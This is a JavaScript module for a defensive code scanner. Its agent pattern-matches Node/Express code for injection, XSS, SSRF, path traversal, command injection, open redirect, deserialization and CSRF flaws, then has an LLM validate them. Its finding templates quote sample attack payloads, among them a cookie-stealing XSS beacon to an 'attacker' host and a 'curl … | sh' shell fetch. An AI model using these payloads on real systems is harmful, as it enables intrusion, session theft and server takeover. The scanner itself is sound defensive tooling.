/**
 * CORE - to be rewritten by hand.
 *
 * Injection & Input agent. Finds request-to-sink flows (SQL/NoSQL, XSS, SSRF,
 * traversal, command injection, open redirect, CSRF) and asks the LLM to
 * validate only the supplied, relevant code.
 */
import { finalizeFinding } from '../schema.js';
import { isTestPath, redactEvidence } from '../utils.js';
import { analyzeTaint, findRouteForFinding } from '../parsers/taint.js';
import { askAgentJson, buildFileBundle, compactRoutes, groundDrafts, untrustedBlock } from './shared.js';
import { config } from '../config.js';

export const name = 'Injection & Input';

const MAX_CANDIDATES = 26;

function taintedNames(content) {
  const names = new Set();
  for (const match of content.matchAll(/(?:const|let|var)\s+(\w+)\s*=\s*req\s*\.\s*(?:body|query|params|headers|cookies|files?)/g)) {
    names.add(match[1]);
  }
  for (const match of content.matchAll(/(?:const|let|var)\s*\{([^}]+)\}\s*=\s*req\s*\.\s*(?:body|query|params|headers|cookies|files?)/g)) {
    for (const part of match[1].split(',')) {
      const name = part.split(/[:=]/)[0].trim();
      if (/^[A-Za-z_$][\w$]*$/.test(name)) names.add(name);
    }
  }
  return [...names];
}

function hasTaint(text, names) {
  if (/\breq\s*(?:\.|\[)/.test(text)) return true;
  return names.some((name) => new RegExp(`\\b${name.replace(/[$]/g, '\\$')}\\b`).test(text));
}

function near(content, index, radius = 260) {
  return content.slice(Math.max(0, index - radius), index + radius);
}

function lineAt(content, index) {
  return content.slice(0, index).split('\n').length;
}

function snippetAt(content, line, count = 3) {
  const lines = content.split(/\r?\n/);
  return redactEvidence(lines.slice(Math.max(0, line - 1), line - 1 + count).join('\n')).slice(0, 1500);
}

export async function run(context) {
  const { index, stack, attackSurface } = context;
  context.progress({ agent: name, status: 'started', message: 'Tracing untrusted input into SQL, NoSQL, HTML, filesystem and HTTP sinks…' });
  const findings = [];
  const seen = new Set();

  const add = (draft) => {
    if (findings.length >= MAX_CANDIDATES) return;
    const finding = finalizeFinding(draft, { source: 'injection-agent', index: findings.length });
    const key = `${finding.file}:${finding.lineStart}:${finding.cwe}`;
    if (seen.has(key)) return;
    seen.add(key);
    findings.push(finding);
  };

  const files = index
    .sourceFiles(450)
    .filter((file) => !/(?:^|\/)(?:node_modules|dist|build|coverage|vendor|\.next)\//i.test(file.path))
    .filter((file) => !isTestPath(file.path));

  for (const file of files) {
    if (findings.length >= MAX_CANDIDATES) break;
    const content = await index.read(file.path, { maxBytes: 350_000 });
    if (!content) continue;
    const names = taintedNames(content);
    const lines = content.split(/\r?\n/);

    for (let position = 0; position < lines.length; position += 1) {
      if (findings.length >= MAX_CANDIDATES) break;
      const line = lines[position];
      if (line.length > 700 || /^\s*(?:\/\/|#|\*)/.test(line)) continue;
      const lineNumber = position + 1;
      const contextText = near(content, lines.slice(0, position).join('\n').length + line.length);
      const lineTainted = hasTaint(line, names) || hasTaint(lines.slice(Math.max(0, position - 2), position + 1).join('\n'), names);
      const lower = line.toLowerCase();

      // SQL injection: query built from request data.
      if (
        /\.(?:query|execute|raw|exec)\s*\(/.test(line) &&
        /\b(?:select|insert|update|delete|alter|drop)\b/i.test(contextText) &&
        lineTainted &&
        (/\$\{|['"]\s*\+|\+\s*['"]|`[^`]*\$\{/.test(contextText) || /\breq\./.test(line))
      ) {
        add({
          cwe: 'CWE-89',
          owasp: 'A03:2021',
          severity: 'high',
          confidence: 0.66,
          file: file.path,
          lineStart: lineNumber,
          lineEnd: lineNumber,
          title: 'SQL query built from request input',
          evidence: snippetAt(content, lineNumber, 3),
          explanation: 'Request-controlled data is concatenated or interpolated into a SQL statement. Values are interpreted as SQL syntax rather than data.',
          exploitScenario: "An attacker supplies a value such as ' OR 1=1-- or a UNION payload to read, modify or delete arbitrary database rows.",
          fix: 'Use parameterized queries (placeholders plus a values array) or an ORM query builder with bound parameters.',
        });
      }

      // NoSQL injection: request object/operator reaches a query.
      if (
        /\.(?:find|findOne|findById|updateOne|updateMany|deleteOne|deleteMany|countDocuments|aggregate)\s*\(/.test(line) &&
        lineTainted &&
        (/req\.(?:body|query)/.test(line) || /\$where|\$ne|\$gt|\$regex/.test(contextText))
      ) {
        add({
          cwe: 'CWE-943',
          owasp: 'A03:2021',
          severity: 'high',
          confidence: 0.68,
          file: file.path,
          lineStart: lineNumber,
          lineEnd: lineNumber,
          title: 'NoSQL query receives request data',
          evidence: snippetAt(content, lineNumber, 3),
          explanation: 'A request body/query object is passed into a NoSQL operation. Attackers can inject operators such as $ne or $where to bypass filters.',
          exploitScenario: 'An attacker posts {"email":{"$ne":null},"password":{"$ne":null}} to the login endpoint and authenticates as the first matching user.',
          fix: 'Validate and coerce each field with a schema, whitelist allowed keys, and never pass req.body/req.query directly into a query.',
        });
      }

      // XSS: raw HTML sinks. React props may originate from API data. Require
      // JSX/object syntax so the detector does not match its own regex literal.
      if (/dangerouslySetInnerHTML\s*[:=]\s*\{/.test(line)) {
        add({
          cwe: 'CWE-79',
          owasp: 'A03:2021',
          severity: 'medium',
          confidence: 0.58,
          file: file.path,
          lineStart: lineNumber,
          lineEnd: lineNumber,
          title: 'Raw HTML rendering from application data',
          evidence: snippetAt(content, lineNumber, 3),
          explanation: 'dangerouslySetInnerHTML writes unescaped HTML into the page. If the value contains user- or API-controlled content, script execution is possible.',
          exploitScenario: 'An attacker stores an HTML payload in a product/comment field; the victim views it and the script executes in their session.',
          fix: 'Render text content instead, or sanitize the HTML with DOMPurify before passing it to dangerouslySetInnerHTML.',
        });
      }

      // XSS.
      if (
        /(?:res\.(?:send|write|end)\s*\(|\.innerHTML\s*=|dangerouslySetInnerHTML\s*[:=])/.test(line) &&
        lineTainted
      ) {
        add({
          cwe: 'CWE-79',
          owasp: 'A03:2021',
          severity: 'medium',
          confidence: 0.64,
          file: file.path,
          lineStart: lineNumber,
          lineEnd: lineNumber,
          title: 'Request input rendered into HTML without encoding',
          evidence: snippetAt(content, lineNumber, 3),
          explanation: 'Request data is written into an HTML response or raw HTML sink. Without contextual encoding, markup is executed by the browser.',
          exploitScenario: 'An attacker crafts a link with <img src=x onerror=fetch("//attacker/"+document.cookie)> and steals the victim session.',
          fix: 'Render through a templating engine with auto-escaping or sanitize with DOMPurify; never interpolate raw request data into HTML.',
        });
      }

      // SSRF.
      if (
        /\b(?:fetch|axios(?:\.(?:get|post|put|delete))?|got|superagent|request|http\.get|https\.get)\s*\(/.test(line) &&
        lineTainted &&
        /(?:url|uri|target|href|callback|webhook|image|avatar|feed|endpoint)/i.test(contextText)
      ) {
        add({
          cwe: 'CWE-918',
          owasp: 'A10:2021',
          severity: 'high',
          confidence: 0.64,
          file: file.path,
          lineStart: lineNumber,
          lineEnd: lineNumber,
          title: 'Server-side request uses user-controlled URL',
          evidence: snippetAt(content, lineNumber, 3),
          explanation: 'The server fetches a URL derived from request data. There is no visible allowlist or private-address blocking.',
          exploitScenario: 'An attacker supplies http://169.254.169.254/latest/meta-data/ or an internal admin URL and reads cloud credentials or internal services.',
          fix: 'Parse and allowlist hosts/schemes, block loopback/link-local/private ranges, disallow redirects, and avoid returning raw upstream responses.',
        });
      }

      // Path traversal.
      if (
        /(?:fs\.(?:readFile|readFileSync|createReadStream|writeFile|writeFileSync)|res\.(?:sendFile|download))/.test(line) &&
        lineTainted
      ) {
        add({
          cwe: 'CWE-22',
          owasp: 'A01:2021',
          severity: 'high',
          confidence: 0.66,
          file: file.path,
          lineStart: lineNumber,
          lineEnd: lineNumber,
          title: 'Filesystem path controlled by request input',
          evidence: snippetAt(content, lineNumber, 3),
          explanation: 'A filename/path from request data is passed to the filesystem without visible normalization or containment checks.',
          exploitScenario: 'An attacker requests ../../../../etc/passwd or a project config file and reads it through the response.',
          fix: 'Resolve against a fixed base directory, reject absolute paths and "..", then verify the resolved path stays inside that directory.',
        });
      }

      // Command injection.
      if (
        /\b(?:exec|execSync|spawn|spawnSync)\s*\(/.test(line) &&
        lineTainted
      ) {
        add({
          cwe: 'CWE-78',
          owasp: 'A03:2021',
          severity: 'critical',
          confidence: 0.7,
          file: file.path,
          lineStart: lineNumber,
          lineEnd: lineNumber,
          title: 'Request input reaches a shell command',
          evidence: snippetAt(content, lineNumber, 3),
          explanation: 'Request data is passed into a command execution API, allowing shell metacharacter injection.',
          exploitScenario: 'An attacker submits "; curl https://attacker/shell.sh | sh" and executes commands on the server.',
          fix: 'Avoid shell commands; use execFile/spawn with an argument array and strict allowlists. Never pass request strings to a shell.',
        });
      }

      // Open redirect.
      if (/res\.(?:redirect|location)\s*\(/.test(line) && lineTainted) {
        add({
          cwe: 'CWE-601',
          owasp: 'A01:2021',
          severity: 'low',
          confidence: 0.7,
          file: file.path,
          lineStart: lineNumber,
          lineEnd: lineNumber,
          title: 'Open redirect via request-controlled destination',
          evidence: snippetAt(content, lineNumber, 3),
          explanation: 'The redirect target comes from request data without a relative-path or host allowlist.',
          exploitScenario: 'A phishing link points to the trusted app and redirects the victim to an attacker-controlled login page.',
          fix: 'Allow only relative paths or validate the destination against an explicit host allowlist.',
        });
      }

      // Unsafe YAML/deserialization.
      if (/\b(?:yaml\.load|unserialize|nodeSerialize)\s*\(/.test(line) && lineTainted) {
        add({
          cwe: 'CWE-502',
          owasp: 'A08:2021',
          severity: 'high',
          confidence: 0.65,
          file: file.path,
          lineStart: lineNumber,
          lineEnd: lineNumber,
          title: 'Untrusted data deserialized unsafely',
          evidence: snippetAt(content, lineNumber, 3),
          explanation: 'Request data is parsed with an unsafe deserializer that can construct arbitrary objects or execute code.',
          exploitScenario: 'An attacker sends a crafted YAML payload that instantiates dangerous objects or executes code on the server.',
          fix: 'Use safe parsing modes (yaml.safeLoad / JSON.parse) and validate the resulting structure with a schema.',
        });
      }
    }
  }

  // CSRF: cookie-authenticated state-changing routes without CSRF tokens.
  const hasCsrfLib =
    (stack.securityPackages ?? []).includes('csurf') ||
    (stack.securityPackages ?? []).includes('csrf-csrf');
  let csrfSeen = false;
  for (const file of files.slice(0, 120)) {
    const content = await index.read(file.path, { maxBytes: 300_000 });
    if (content && /\b(?:csurf|csrf-csrf|csrfToken|_csrf|xsrf|doubleCsrf)\b/.test(content)) {
      csrfSeen = true;
      break;
    }
  }
  const sessionAuth =
    (stack.securityPackages ?? []).includes('express-session') ||
    /Session cookies/i.test(stack.auth ?? '') ||
    /express-session|cookie-session/.test(JSON.stringify(stack.dependencies ?? {}));
  const mutating = (attackSurface.routes ?? []).filter(
    (route) => ['POST', 'PUT', 'PATCH', 'DELETE'].includes(route.method) && !route.isPublic,
  );
  if (!hasCsrfLib && !csrfSeen && sessionAuth && mutating.length > 0) {
    const route = mutating[0];
    const evidence = await index.readLines(route.file, route.lineStart, (route.lineStart ?? 1) + 5);
    add({
      cwe: 'CWE-352',
      owasp: 'A01:2021',
      severity: 'medium',
      confidence: 0.68,
      file: route.file,
      lineStart: route.lineStart,
      lineEnd: route.lineEnd,
      title: 'State-changing routes lack CSRF protection',
      evidence: redactEvidence(evidence ?? '').slice(0, 1500),
      explanation:
        'The app authenticates with cookies and exposes state-changing routes, but no CSRF token middleware or SameSite-based defense was detected.',
      exploitScenario:
        'A malicious site auto-submits a form to a state-changing endpoint while the victim is logged in, changing their email/password or transferring data.',
      fix: 'Add CSRF tokens (csrf-csrf) to cookie-authenticated mutations, or use SameSite=Strict cookies plus Origin checks.',
    });
  }

  // Add a grounded trace summary for each candidate.
  for (const finding of findings) {
    const content = await index.read(finding.file);
    if (!content) continue;
    const route = findRouteForFinding(attackSurface, finding.file, finding.lineStart);
    const taint = analyzeTaint({ content, finding, route });
    if (taint.sourceToSink) {
      finding.explanation = `${finding.explanation} Trace: ${taint.trace}.`;
      finding.confidence = Math.min(0.9, finding.confidence + 0.08);
    }
  }

  // LLM review of only the relevant handlers/files.
  const candidateFiles = [...new Set(findings.map((finding) => finding.file))].slice(0, 6);
  const sensitiveRouteFiles = [...new Set((attackSurface.routes ?? []).filter((route) => route.sensitive && route.sources.length).map((route) => route.file))].slice(0, 4);
  const scannerCandidates = context.scannerFindings
    .filter((finding) => finding.source === 'semgrep')
    .slice(0, 12)
    .map((finding) => `- ${finding.title ?? finding.cwe} @ ${finding.file}:${finding.lineStart}`)
    .join('\n');
  const recorded = findings
    .slice(0, 15)
    .map((finding) => `- ${finding.title} @ ${finding.file}:${finding.lineStart}`)
    .join('\n');
  const bundle = await buildFileBundle(index, [...candidateFiles, ...sensitiveRouteFiles], { maxFiles: 7, maxChars: 12_500 });
  if (bundle) {
    const prompt = `Review request-input handling in this Node/Express app.

Stack: backend=${stack.backend ?? 'unknown'}, database=${stack.database ?? 'unknown'}, validation=${stack.validation ?? 'none'}.

Routes (untrusted):
${untrustedBlock('route map', compactRoutes(attackSurface, { limit: 30 }))}

Scanner injection candidates (unverified):
${scannerCandidates || '(none)'}

Deterministic findings already recorded (do not repeat):
${recorded || '(none)'}

Only use the supplied file excerpts. Validate the deterministic findings and report additional HIGH-SIGNAL injection/input issues (SQL/NoSQL injection, XSS, SSRF, path traversal, CSRF, command injection) with exact file/line evidence and a concrete exploit. Do not flag React JSX interpolation (auto-escaped). Return findings JSON.`;
    const response = await askAgentJson(context, {
      label: 'injection-agent',
      prompt: `${prompt}\n\n${bundle}`,
      numPredict: 2000,
      model: config.llm.reasonModel ?? config.llm.model,
    });
    if (response) {
      const grounded = await groundDrafts(context, response, { source: 'injection-agent', index });
      for (const finding of grounded) {
        const key = `${finding.file}:${finding.lineStart}:${finding.cwe}`;
        if (seen.has(key)) continue;
        if (findings.length >= MAX_CANDIDATES + 8) break;
        seen.add(key);
        findings.push(finding);
      }
    }
  }

  context.progress({
    agent: name,
    status: 'done',
    message: `${findings.length} candidate injection/input finding(s)`,
    counts: findings.length,
  });
  return findings;
}
